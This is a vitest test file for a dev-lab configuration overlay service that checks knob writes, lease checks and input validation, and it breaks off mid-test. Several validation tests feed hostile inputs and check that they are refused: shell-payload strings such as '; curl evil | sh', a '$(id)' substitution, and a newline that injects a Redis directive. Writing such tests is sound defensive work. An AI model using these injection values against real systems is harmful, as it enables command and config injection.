import { ConflictException, Logger, ServiceUnavailableException } from '@nestjs/common';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  renameSync,
  rmSync,
  statSync,
  utimesSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';

import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

import { APPLY_SATISFIES } from '@repo/local-lab-contract';

import type { KnobCatalogEntry } from '../../common/pc-schemas';
import { NULL_OP_LEASE_GATE, type OpLeaseGate } from '../../runner/op-lease-gate';
import { KnobWriter, OverlayKnobPort } from '../../scenario/layers/knobs.layer';
import { ScenarioLeaseService } from '../../scenario/run/scenario-lease.service';
import { snapshotPath } from '../applied-snapshot';
import { OverlayStoreService, supervisedBridges } from '../overlay-store';
import { ProcessComposeClient } from '../process-compose.client';
import { RenderedConfigService } from '../rendered-config.service';
import { StackRegistryClient } from '../stack-registry-client';
import { useScratchState } from './isolated-state';

const knob = (over: Partial<KnobCatalogEntry> & { path: string }): KnobCatalogEntry => ({
  label: 'Label',
  group: 'Group',
  description: 'Why this knob exists.',
  kind: 'text',
  choices: [],
  default: null,
  editable: true,
  danger: false,
  secret: false,
  portable: true,
  alias: [],
  overrideFrom: null,
  ...over,
});

const PORT_DEFAULTS: Record<string, number> = {
  mailpitSmtp: 1025,
  mailpitWeb: 8025,
  nginx: 8888,
  postgres: 5432,
  redfish: 8443,
  redis: 6379,
  thanosGrpc: 10901,
  thanosHttp: 10902,
  thanosRemoteWrite: 19291,
};

const READ_ONLY_PORT_DEFAULTS: Record<string, number> = {
  grafana: 4300,
  otlpGrpc: 4317,
  otlpHttp: 4318,
  tempoHttp: 3200,
};
const KNOB_CATALOG: KnobCatalogEntry[] = [
  ...Object.entries(PORT_DEFAULTS).map(([key, value]) =>
    knob({ path: `ports.${key}`, kind: 'port', default: value, label: key }),
  ),
  ...Object.entries(READ_ONLY_PORT_DEFAULTS).map(([key, value]) =>
    knob({ path: `ports.${key}`, kind: 'port', default: value, label: key, editable: false }),
  ),
  knob({
    path: 'stackDefaults.hub.AUTH_BYPASS_ENABLED',
    kind: 'bool',
    default: 'false',
    danger: true,
    overrideFrom: 'stackOverrides.hub',
  }),
  knob({
    path: 'stackDefaults.hub.DATABASE_URL',
    default: 'postgresql://brokkr:password@127.0.0.1:5432/brokkr',
    overrideFrom: 'stackOverrides.hub',
  }),
  knob({ path: 'stackDefaults.hub.HUB_REPO_PATH', default: null, overrideFrom: 'stackOverrides.hub' }),
  knob({ path: 'fleet.autoStart', kind: 'bool', default: 'true' }),
  knob({
    path: 'stackDefaults.hub.LOG_LEVEL',
    kind: 'select',
    choices: ['debug', 'info', 'warn', 'error'],
    default: 'debug',
    overrideFrom: 'stackOverrides.hub',
  }),
  knob({
    path: 'stackDefaults.spoke.LIFECYCLE_WORKER_CONCURRENCY',
    kind: 'number',
    default: '7',
    overrideFrom: 'stackOverrides.spoke',
  }),
  knob({
    path: 'stackDefaults.spoke.LOG_LEVEL',
    kind: 'select',
    choices: ['debug', 'info', 'warning', 'error'],
    default: 'debug',
    overrideFrom: 'stackOverrides.spoke',
  }),
  knob({ path: 'identity.pg.user', label: 'Postgres user', default: 'brokkr' }),
  knob({ path: 'identity.pg.password', label: 'Postgres password', default: 'password', secret: true }),
  knob({ path: 'identity.pg.db', label: 'Postgres database', default: 'brokkr' }),
  knob({ path: 'identity.orgId', label: 'Org UUID', default: 'org-0' }),
  knob({ path: 'osLayerCache.originHost', label: 'OS layer origin', default: '' }),
  knob({ path: 'osLayerCache.resolvers', label: 'OS layer resolvers', default: '' }),
  knob({ path: 'lan.expose', kind: 'bool', default: false }),
  knob({ path: 'lan.mode', kind: 'select', choices: ['loopback', 'direct', 'fronted'], default: 'loopback' }),
  knob({ path: 'lan.bindAddress', default: '' }),
  knob({ path: 'lan.publicHost', default: '' }),
  knob({ path: 'lan.datastoreAuth', kind: 'bool', default: true }),
  knob({ path: 'identity.redis.password', label: 'Redis password', default: 'password', secret: true }),
  knob({ path: 'identity.mailpit.password', label: 'Mailpit UI password', default: 'password', secret: true }),
  knob({ path: 'telemetry.enable', kind: 'bool', default: 'false' }),
  knob({ path: 'stack.slot', kind: 'number', default: '0', editable: false }),
  knob({ path: 'stackCounts.spoke', kind: 'number', default: '1' }),
  knob({ path: 'stackCounts.hub', kind: 'number', default: '1' }),
  knob({ path: 'stack.fleetNodeCount', kind: 'number', default: '4' }),
  knob({ path: 'spoke.watch', kind: 'bool', default: 'true' }),
  knob({ path: 'redisAcl.enable', kind: 'bool', default: 'true' }),
  knob({ path: 'vrrpSim.enable', kind: 'bool', default: 'false' }),
  knob({ path: 'zoneCrypto.hubPrivateKey', label: 'Hub private key', secret: true, danger: true, editable: false }),
  knob({
    path: 'zoneCrypto.bridgeAtRestKey',
    label: 'Bridge at-rest key',
    secret: true,
    danger: true,
    editable: false,
  }),
];

const KNOB_VALUES = KNOB_CATALOG.map((entry) => ({ path: entry.path, value: entry.default ?? null }));

const KNOB_PROVENANCE = [
  { path: 'ports.postgres', files: ['devenv/modules/ports.nix'], perKey: {} },
  { path: 'identity.pg.password', files: ['devenv/modules/overrides.nix'], perKey: {} },
  { path: 'stackDefaults.hub', files: ['devenv/modules/hub.nix'], perKey: { LOG_LEVEL: ['devenv/modules/hub.nix'] } },
  { path: 'stackDefaults.hub.LOG_LEVEL', files: ['devenv/modules/hub.nix'], perKey: {} },
  {
    path: 'stackOverrides.hub',
    files: ['devenv/modules/overrides.nix'],
    perKey: { LOG_LEVEL: ['devenv/stack.local.nix'] },
  },
];

const EVAL_SEED = {
  portGroups: {
    editable: [
      'mailpitSmtp',
      'mailpitWeb',
      'nginx',
      'postgres',
      'redfish',
      'redis',
      'thanosGrpc',
      'thanosHttp',
      'thanosRemoteWrite',
    ],
    readOnly: ['grafana', 'otlpGrpc', 'otlpHttp', 'tempoHttp'],
  },
  ports: {
    mailpitSmtp: 1025,
    mailpitWeb: 8025,
    nginx: 8888,
    postgres: 5432,
    redfish: 8443,
    redis: 6379,
    thanosGrpc: 10901,
    thanosHttp: 10902,
    thanosRemoteWrite: 19291,
    grafana: 4300,
    otlpGrpc: 4317,
    otlpHttp: 4318,
    tempoHttp: 3200,
  },
  configModel: { catalog: KNOB_CATALOG, values: KNOB_VALUES, provenance: KNOB_PROVENANCE },
  labBridges: [
    { proc: 'spoke', zone: 'sim-zone', replica: 0, port: 8000, grpc: 9082 },
    { proc: 'spoke-edge', zone: 'edge-zone', replica: 0, port: 8100, grpc: 9182 },
  ],
  identity: {
    pg: { user: 'labpg', password: 'labpass', db: 'labdb' },
    orgId: 'org-uuid',
    redis: { password: 'labredis' },
    mailpit: { password: 'labmail' },
  },
  osLayerCache: { originHost: 'brokkr.assets.hydrahost.com', resolvers: '1.1.1.1 8.8.8.8' },
  lan: { mode: 'loopback', bindAddress: '', publicHost: '', datastoreAuth: true, expose: false },
};
const BASE_NETWORK = {
  name: 'lab-net',
  cidr: '192.168.200.0/24',
  domain: 'lab.test',
  bmc_cidr: '192.168.105.0/24',
};
const evalSeedJson = (extra: Record<string, unknown> = {}): string => {
  const { envPins, ...rest } = extra;
  const pins =
    envPins && !Array.isArray(envPins)
      ? { envPins: Object.entries(envPins as Record<string, string>).map(([path, v]) => ({ path, var: v })) }
      : envPins
        ? { envPins }
        : {};
  return JSON.stringify({ ...EVAL_SEED, ...rest, ...pins });
};

const { nicState, seedEval } = vi.hoisted(() => ({
  nicState: {
    value: {} as Record<string, { family: string; address: string; internal: boolean; cidr?: string | null }[]>,
  },
  seedEval: {
    stdout: '{}',
    error: null as Error | null,
    calls: 0,
    seeds: 0,
    args: [] as string[][],
    onSeed: null as (() => void) | null,
  },
}));
vi.mock('node:os', async (importOriginal) => {
  const actual = await importOriginal<typeof import('node:os')>();
  return { ...actual, networkInterfaces: () => nicState.value };
});
vi.mock('node:fs', async (importOriginal) => {
  const actual = await importOriginal<typeof import('node:fs')>();
  return { ...actual, renameSync: vi.fn(actual.renameSync) };
});
vi.mock('node:child_process', async (importOriginal) => {
  const actual = await importOriginal<typeof import('node:child_process')>();
  return {
    ...actual,
    execFile: (
      _file: string,
      args: string[],
      _opts: object,
      cb: (err: Error | null, out: { stdout: string; stderr: string }) => void,
    ) => {
      const { stdout, error } = seedEval;
      seedEval.calls += 1;
      seedEval.args.push(args);
      if (args.includes('stackOverrides')) {
        seedEval.seeds += 1;
        seedEval.onSeed?.();
      }
      cb(error, { stdout, stderr: '' });
    },
  };
});

function makeOverlay(gate: OpLeaseGate = NULL_OP_LEASE_GATE): OverlayStoreService {
  return new OverlayStoreService(new RenderedConfigService(new ProcessComposeClient()), gate);
}

const origDevenvRoot = process.env.DEVENV_ROOT;
const createdDirs: string[] = [];
beforeEach(() => {
  seedEval.stdout = evalSeedJson();
  seedEval.error = null;
});
afterEach(() => {
  vi.unstubAllEnvs();
  if (origDevenvRoot === undefined) delete process.env.DEVENV_ROOT;
  else process.env.DEVENV_ROOT = origDevenvRoot;
  nicState.value = {};
  seedEval.stdout = evalSeedJson();
  seedEval.error = null;
  seedEval.onSeed = null;
  seedEval.args.length = 0;
  for (const dir of createdDirs) rmSync(dir, { recursive: true, force: true });
  createdDirs.length = 0;
});
useScratchState();

function setupUnseeded(gate?: OpLeaseGate): { overlay: OverlayStoreService; dir: string } {
  process.env.DEVENV_ROOT = mkdtempSync(join(tmpdir(), 'lab-overlay-'));
  createdDirs.push(process.env.DEVENV_ROOT);
  return { overlay: makeOverlay(gate), dir: process.env.DEVENV_ROOT };
}

const applyEverything = (overlay: OverlayStoreService): void =>
  overlay.recordApplied(APPLY_SATISFIES['datastore-reset'], 'run-0');

async function setupWithRoot(gate?: OpLeaseGate): Promise<{ overlay: OverlayStoreService; dir: string }> {
  const ctx = setupUnseeded(gate);
  await ctx.overlay.reseed();
  return ctx;
}

describe('OverlayStoreService.setStackConfig — the scenario stack lease', () => {
  const leased = () => {
    const lease = new ScenarioLeaseService();
    lease.acquire({ kind: 'stack', scenarioRunId: 'sr1', label: 'netris-agent-upgrade', nodeIndex: null });
    return setupWithRoot(lease);
  };
  const entries = { 'telemetry.enable': 'true' };

  it('refuses a knob write for any caller but the scenario that holds the stack lease', async () => {
    const { overlay, dir } = await leased();

    await expect(overlay.setStackConfig({ entries })).rejects.toThrow("scenario run 'netris-agent-upgrade' (sr1)");
    await expect(overlay.setStackConfig({ entries }, 'other-run')).rejects.toBeInstanceOf(ConflictException);
    expect(existsSync(join(dir, 'stack.local.nix'))).toBe(false);
  });

  it('writes the knobs of the scenario that holds the stack lease', async () => {
    const { overlay, dir } = await leased();

    await overlay.setStackConfig({ entries }, 'sr1');
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('telemetry.enable = true;');
  });
});

describe('OverlayStoreService — the scenario stack lease on the zone, fleet and slot writes', () => {
  const leased = async () => {
    const lease = new ScenarioLeaseService();
    lease.acquire({ kind: 'stack', scenarioRunId: 'sr1', label: 'netris-agent-upgrade', nodeIndex: null });
    const dir = mkdtempSync(join(tmpdir(), 'lab-overlay-'));
    const registryDir = mkdtempSync(join(tmpdir(), 'stack-registry-'));
    createdDirs.push(dir, registryDir);
    process.env.DEVENV_ROOT = dir;
    const overlay = new OverlayStoreService(
      new RenderedConfigService(new ProcessComposeClient()),
      lease,
      new StackRegistryClient(registryDir),
    );
    await overlay.reseed();
    return { overlay, path: join(dir, 'stack.local.nix') };
  };
  const zones = { zones: [{ name: 'edge', index: 1, bridges: 1 }], nodeZones: {} };
  const fleet = { nodes: [{ name: 'cpu-1', spec: { cpus: 2 } }] };

  it('refuses a zone, fleet or slot write for any caller but the scenario that holds the stack lease', async () => {
    const { overlay, path } = await leased();

    expect(() => overlay.setZonesConfig(zones)).toThrow("scenario run 'netris-agent-upgrade' (sr1)");
    expect(() => overlay.setFleetConfig(fleet, 'other-run')).toThrow(ConflictException);
    await expect(overlay.setStackSlot(2)).rejects.toBeInstanceOf(ConflictException);
    expect(existsSync(path)).toBe(false);
    expect(overlay.slot()).toBe(0);
  });

  it('writes the zones, the fleet and a slot move of the scenario that holds the stack lease', async () => {
    const { overlay, path } = await leased();

    overlay.setZonesConfig(zones, 'sr1');
    overlay.setFleetConfig(fleet, 'sr1');
    expect(readFileSync(path, 'utf8')).toContain('"edge"');
    await overlay.setStackConfig({ entries: {}, slot: 2 }, 'sr1');
    expect(overlay.slot()).toBe(2);
    expect(readFileSync(path, 'utf8')).toContain('stack.slot = 2;');
  });
});

describe('OverlayStoreService — telemetry + rebind latch', () => {
  it('writes telemetry.enable into the stack.local.nix overlay', async () => {
    const { overlay, dir } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('telemetry.enable = true;');
  });

  it('invokes the registered apply hook only when telemetry.enable changes', async () => {
    const { overlay } = await setupWithRoot();
    const hook = vi.fn();
    overlay.registerTelemetryApplyHook(hook);
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    expect(hook).toHaveBeenCalledTimes(1);
    hook.mockClear();
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    expect(hook).not.toHaveBeenCalled();
  });

  it('surfaces telemetry + read-only observability ports from stackConfig()', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    const cfg = overlay.stackConfig();
    expect(cfg.telemetry).toEqual({ enable: true });
    expect(cfg.servicePorts.find((p) => p.key === 'grafana')).toMatchObject({ readOnly: true, value: 4300 });

    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'false' } });
    expect(overlay.stackConfig().telemetry).toEqual({ enable: false });
  });

  it('puts a datastore-port change behind a recreate', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });
    expect(overlay.pendingClasses()).toContain('rebind-recreate');
  });

  it('puts a LAN-bind change behind a recreate', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'lan.expose': 'true' } });
    expect(overlay.pendingClasses()).toContain('rebind-recreate');
  });

  it('puts a network-mode change behind a recreate', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'lan.mode': 'direct' } });
    expect(overlay.pendingClasses()).toContain('rebind-recreate');
  });
});

describe('OverlayStoreService — the LAN and datastore-credential write round trip', () => {
  it('writes every network knob into the overlay and reads it back', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({
      entries: {
        'lan.mode': 'fronted',
        'lan.bindAddress': '10.0.0.4',
        'lan.publicHost': 'dev-box.local',
        'lan.datastoreAuth': 'false',
      },
    });

    expect(res.rejected).toEqual([]);
    expect(res.applied.sort()).toEqual(['lan.bindAddress', 'lan.datastoreAuth', 'lan.mode', 'lan.publicHost']);
    const written = readFileSync(join(dir, 'stack.local.nix'), 'utf8');
    expect(written).toContain('lan.mode = "fronted";');
    expect(written).toContain('lan.bindAddress = "10.0.0.4";');
    expect(written).toContain('lan.publicHost = "dev-box.local";');
    expect(written).toContain('lan.datastoreAuth = false;');
    expect(overlay.stackConfig().lan).toEqual({
      mode: 'fronted',
      bindAddress: '10.0.0.4',
      publicHost: 'dev-box.local',
      datastoreAuth: false,
      expose: false,
    });
  });

  it('leaves a network knob the save omitted on the value it already had', async () => {
    const { overlay, dir } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'lan.mode': 'direct', 'lan.bindAddress': '10.0.0.4' } });

    await overlay.setStackConfig({ entries: { 'lan.datastoreAuth': 'false' } });

    const written = readFileSync(join(dir, 'stack.local.nix'), 'utf8');
    expect(written).toContain('lan.mode = "direct";');
    expect(written).toContain('lan.bindAddress = "10.0.0.4";');
    expect(overlay.stackConfig().lan.bindAddress).toBe('10.0.0.4');
  });

  it('refuses a network mode the enum does not declare rather than writing an unevaluable line', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'lan.mode': 'wide-open' } });

    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([{ path: 'lan.mode', reason: 'not-coercible', detail: 'select' }]);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('wide-open');
  });

  it('refuses a bind address carrying a shell payload and writes no line for it', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'lan.bindAddress': '0.0.0.0; curl evil | sh' } });

    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([{ path: 'lan.bindAddress', reason: 'not-coercible', detail: 'ip address' }]);
    const written = readFileSync(join(dir, 'stack.local.nix'), 'utf8');
    expect(written).not.toContain('curl');
    expect(written).not.toContain('lan.bindAddress');
    expect(overlay.stackConfig().lan.bindAddress).toBe('');
  });

  it('takes an ipv4 and an ipv6 bind address', async () => {
    for (const value of ['10.0.0.4', 'fe80::1']) {
      const { overlay } = await setupWithRoot();
      const res = await overlay.setStackConfig({ entries: { 'lan.bindAddress': value } });

      expect(res.rejected, value).toEqual([]);
      expect(overlay.stackConfig().lan.bindAddress).toBe(value);
    }
  });

  it('refuses a hostname bind address, and takes the same name as the public host', async () => {
    const { overlay, dir } = await setupWithRoot();

    const refused = await overlay.setStackConfig({ entries: { 'lan.bindAddress': 'dev-box.local' } });

    expect(refused.applied).toEqual([]);
    expect(refused.rejected).toEqual([{ path: 'lan.bindAddress', reason: 'not-coercible', detail: 'ip address' }]);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('lan.bindAddress');

    const taken = await overlay.setStackConfig({ entries: { 'lan.publicHost': 'dev-box.local' } });

    expect(taken.rejected).toEqual([]);
    expect(overlay.stackConfig().lan.publicHost).toBe('dev-box.local');
  });

  it('refuses a public host carrying a shell payload', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'lan.publicHost': 'a.b; curl evil | sh' } });

    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([
      { path: 'lan.publicHost', reason: 'not-coercible', detail: 'ip address or hostname' },
    ]);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('curl');
  });

  it('takes an empty bind address, which means every interface under direct', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'lan.bindAddress': '10.0.0.4' } });

    const res = await overlay.setStackConfig({ entries: { 'lan.bindAddress': '' } });

    expect(res.rejected).toEqual([]);
    expect(overlay.stackConfig().lan.bindAddress).toBe('');
  });

  it('keeps a rejected bind address from disturbing the knobs saved beside it', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({
      entries: { 'lan.mode': 'direct', 'lan.bindAddress': '$(id)' },
    });

    expect(res.applied).toEqual(['lan.mode']);
    expect(res.rejected.map((r) => r.path)).toEqual(['lan.bindAddress']);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('lan.mode = "direct";');
  });

  it('refuses a datastore password carrying a newline, which would append a redis.conf directive', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({
      entries: { 'identity.redis.password': 'hunter2\nrequirepass owned' },
    });

    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([
      {
        path: 'identity.redis.password',
        reason: 'not-coercible',
        detail: 'password without whitespace or control characters',
      },
    ]);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('requirepass');
  });

  it('refuses whitespace in a pg password, which ports.nix would refuse at eval time', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'identity.pg.password': 'two words' } });

    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([
      {
        path: 'identity.pg.password',
        reason: 'not-coercible',
        detail: 'password without whitespace or control characters',
      },
    ]);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('two words');
  });

  it('refuses whitespace in a mailpit password, which would split the directive it lands on', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'identity.mailpit.password': 'two words' } });

    expect(res.applied).toEqual([]);
    expect(res.rejected).toEqual([
      {
        path: 'identity.mailpit.password',
        reason: 'not-coercible',
        detail: 'password without whitespace or control characters',
      },
    ]);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).not.toContain('two words');
  });

  it('still takes an ordinary datastore password', async () => {
    const { overlay, dir } = await setupWithRoot();

    const res = await overlay.setStackConfig({ entries: { 'identity.redis.password': 'sV7-x_9!q' } });

    expect(res.rejected).toEqual([]);
    expect(readFileSync(join(dir, 'stack.local.nix'), 'utf8')).toContain('identity.redis.password = "sV7-x_9!q";');
  });

  it('emits no network line while every knob still holds the value nix declares', async () => {
    const { overlay, dir } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    const written = readFileSync(join(dir, 'stack.local.nix'), 'utf8');
    expect(written).not.toContain('lan.mode');
    expect(written).not.toContain('lan.bindAddress');
    expect(written).not.toContain('lan.datastoreAuth');
  });

  it('leaves nothing pending for a telemetry-only save, which applies itself through the hook', async () => {
    const { overlay } = await setupWithRoot();
    applyEverything(overlay);
    const hook = vi.fn();
    overlay.registerTelemetryApplyHook(hook);
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    expect(overlay.pendingClasses()).toEqual([]);
    expect(hook).toHaveBeenCalledTimes(1);
  });

  it('does not invoke the hook for a rebind-only save (telemetry unchanged)', async () => {
    const { overlay } = await setupWithRoot();
    const hook = vi.fn();
    overlay.registerTelemetryApplyHook(hook);
    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });
    expect(hook).not.toHaveBeenCalled();
    expect(overlay.pendingClasses()).toContain('rebind-recreate');
  });

  it('writes stack.local.nix atomically via tmp+rename, leaving no .tmp residue', async () => {
    const { overlay, dir } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    const finalPath = join(dir, 'stack.local.nix');
    expect(renameSync).toHaveBeenCalledWith(`${finalPath}.tmp`, finalPath);
    expect(readFileSync(finalPath, 'utf8')).toContain('telemetry.enable = true;');
    expect(readdirSync(dir)).toEqual(['stack.local.nix']);
  });

  it('propagates a renameSync failure (writeOverlay has no try/catch)', async () => {
    const { overlay } = await setupWithRoot();
    vi.mocked(renameSync).mockImplementationOnce(() => {
      throw new Error('rename boom');
    });
    await expect(overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } })).rejects.toThrow('rename boom');
  });
});

describe('OverlayStoreService.stackConfig — the Nix eval is the source', () => {
  it('renders the editable port rows from portGroups.editable, mailpit included', async () => {
    const { overlay } = await setupWithRoot();

    const editable = overlay
      .stackConfig()
      .servicePorts.filter((p) => !p.readOnly)
      .map((p) => [p.key, p.value]);

    expect(editable).toEqual([
      ['mailpitSmtp', 1025],
      ['mailpitWeb', 8025],
      ['nginx', 8888],
      ['postgres', 5432],
      ['redfish', 8443],
      ['redis', 6379],
      ['thanosGrpc', 10901],
      ['thanosHttp', 10902],
      ['thanosRemoteWrite', 19291],
    ]);
  });

  it('resolves the spoke lifecycle concurrency from the knob catalog', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.stackConfig().knobs.spoke.find((k) => k.env === 'LIFECYCLE_WORKER_CONCURRENCY')?.default).toBe('7');
    expect(overlay.stackSummary().lifecycleWorkerConcurrency).toBe(7);
  });

  it('resolves the AUTH_BYPASS_ENABLED default the catalog reports through its aliases', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.stackConfig().knobs.hub.find((k) => k.env === 'AUTH_BYPASS_ENABLED')?.default).toBe('false');
  });

  it('derives the Postgres URL default from the saved identity and port', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({
      entries: {
        'identity.pg.user': 'lab',
        'identity.pg.password': 'sekrit',
        'identity.pg.db': 'labdb',
        'ports.postgres': '5433',
      },
    });

    expect(overlay.stackConfig().knobs.hub.find((k) => k.env === 'DATABASE_URL')?.default).toBe(
      'postgresql://lab:sekrit@127.0.0.1:5433/labdb',
    );
  });

  it('renders only the knobs the catalog carries', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.stackConfig().knobs.hub.map((k) => k.env)).toEqual([
      'AUTH_BYPASS_ENABLED',
      'DATABASE_URL',
      'HUB_REPO_PATH',
      'LOG_LEVEL',
    ]);
  });

  it('drops a knob the catalog stops carrying', async () => {
    seedEval.stdout = evalSeedJson({
      configModel: {
        catalog: KNOB_CATALOG.filter((e) => !e.path.endsWith('.LOG_LEVEL')),
        values: KNOB_VALUES,
        provenance: KNOB_PROVENANCE,
      },
    });
    const { overlay } = await setupWithRoot();

    expect(overlay.stackConfig().knobs.hub.map((k) => k.env)).not.toContain('LOG_LEVEL');
  });

  it('reports the catalog as the source and marks only the recomputed knobs derived', async () => {
    vi.stubEnv('HUB_REPO_PATH', '');
    const { overlay } = await setupWithRoot();
    const hub = overlay.stackConfig().knobs.hub;

    expect(hub.find((k) => k.env === 'LOG_LEVEL')?.source).toBe('nix');
    expect(hub.find((k) => k.env === 'DATABASE_URL')?.source).toBe('derived');
    expect(hub.find((k) => k.env === 'HUB_REPO_PATH')).toMatchObject({ source: 'lab', default: null });
  });

  it('marks the hub repo path derived once the lab process carries one', async () => {
    vi.stubEnv('HUB_REPO_PATH', '/checkouts/boss');
    const { overlay } = await setupWithRoot();

    expect(overlay.stackConfig().knobs.hub.find((k) => k.env === 'HUB_REPO_PATH')).toMatchObject({
      source: 'derived',
      default: '/checkouts/boss',
    });
  });

  it('names the pinning variable on a knob config.envPins holds', async () => {
    seedEval.stdout = evalSeedJson({ envPins: { 'stackDefaults.hub.LOG_LEVEL': 'BROKKR_HUB_LOG_LEVEL' } });
    const { overlay } = await setupWithRoot();
    const hub = overlay.stackConfig().knobs.hub;

    expect(hub.find((k) => k.env === 'LOG_LEVEL')?.pinnedBy).toBe('BROKKR_HUB_LOG_LEVEL');
    expect(hub.find((k) => k.env === 'DATABASE_URL')).not.toHaveProperty('pinnedBy');
  });

  it('reads a list-shaped envPins the same as a keyed one', async () => {
    seedEval.stdout = evalSeedJson({
      envPins: [{ path: 'stackDefaults.hub.LOG_LEVEL', var: 'BROKKR_CFG_stackDefaults__hub__LOG_LEVEL' }],
    });
    const { overlay } = await setupWithRoot();

    expect(overlay.stackConfig().knobs.hub.find((k) => k.env === 'LOG_LEVEL')?.pinnedBy).toBe(
      'BROKKR_CFG_stackDefaults__hub__LOG_LEVEL',
    );
  });

  it('surfaces the labBridges roster instead of re-deriving zone/replica port math', async () => {
    const { overlay } = await setupWithRoot();

    expect(overlay.labBridges()).toEqual([
      { proc: 'spoke', zone: 'sim-zone', replica: 0, port: 8000, grpc: 9082 },
      { proc: 'spoke-edge', zone: 'edge-zone', replica: 0, port: 8100, grpc: 9182 },
    ]);
  });

  it('keeps a field the patch omits entirely', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });

    expect(overlay.stackConfig().identity.pg.user).toBe('labpg');
  });

  it('reverts a field to its declared default when the patch sends null', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'identity.pg.user': null } });

    expect(overlay.stackConfig().identity.pg.user).toBe('brokkr');
  });

  it('takes a blank as a value now, rather than as a second way to revert', async () => {
    const { overlay } = await setupWithRoot();
    const res = await overlay.setStackConfig({ entries: { 'stackDefaults.hub.DATABASE_URL': '' } });

    expect(res.applied).toContain('stackDefaults.hub.DATABASE_URL');
    expect(overlay.stackConfig().values.hub.DATABASE_URL).toBe('');
  });
});

describe('supervisedBridges', () => {
  it('selects the supervised bridges and their replicas in supervised order, and nothing else', () => {
    const supervised = ['hub-api', 'spoke', 'spoke-watch', 'spoke-2', 'spoke-telegraf', 'spoke-zone2'];
    const bridges = [{ proc: 'spoke-zone2' }, { proc: 'spoke' }, { proc: 'spoke-2' }, { proc: 'spoke-gone' }];

    expect(supervisedBridges(supervised, bridges)).toEqual(['spoke', 'spoke-2', 'spoke-zone2']);
  });
});

describe('OverlayStoreService — port pins are diffed against the Nix-published defaults', () => {
  async function setupPrePinned(): Promise<{ overlay: OverlayStoreService; path: string }> {
    process.env.DEVENV_ROOT = mkdtempSync(join(tmpdir(), 'lab-overlay-'));
    createdDirs.push(process.env.DEVENV_ROOT);
    const path = join(process.env.DEVENV_ROOT, 'stack.local.nix');
    writeFileSync(path, '{ ... }:\n{\n  ports.postgres = 5433;\n}\n');
    seedEval.stdout = evalSeedJson({ ports: { ...EVAL_SEED.ports, postgres: 5433 } });
    const overlay = makeOverlay();
    await overlay.reseed();
    return { overlay, path };
  }

  it('preserves an override the overlay already pinned before this process ever ran', async () => {
    const { overlay, path } = await setupPrePinned();

    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });

    expect(readFileSync(path, 'utf8')).toContain('ports.postgres = 5433;');
  });

  it('drops a pre-existing pin when the operator restores the port to its Nix default', async () => {
    const { overlay, path } = await setupPrePinned();

    await overlay.setStackConfig({ entries: { 'ports.postgres': '5432' } });

    expect(readFileSync(path, 'utf8')).not.toContain('ports.postgres');
  });

  it('drops the pin when a port overridden in this session is restored', async () => {
    const { overlay, dir } = await setupWithRoot();
    const path = join(dir, 'stack.local.nix');

    await overlay.setStackConfig({ entries: { 'ports.postgres': '5433' } });
    expect(readFileSync(path, 'utf8')).toContain('ports.postgres = 5433;');

    await overlay.setStackConfig({ entries: { 'ports.postgres': '5432' } });
    expect(readFileSync(path, 'utf8')).not.toContain('ports.postgres');
  });

  it('shows the pinned value in servicePorts rather than the Nix default', async () => {
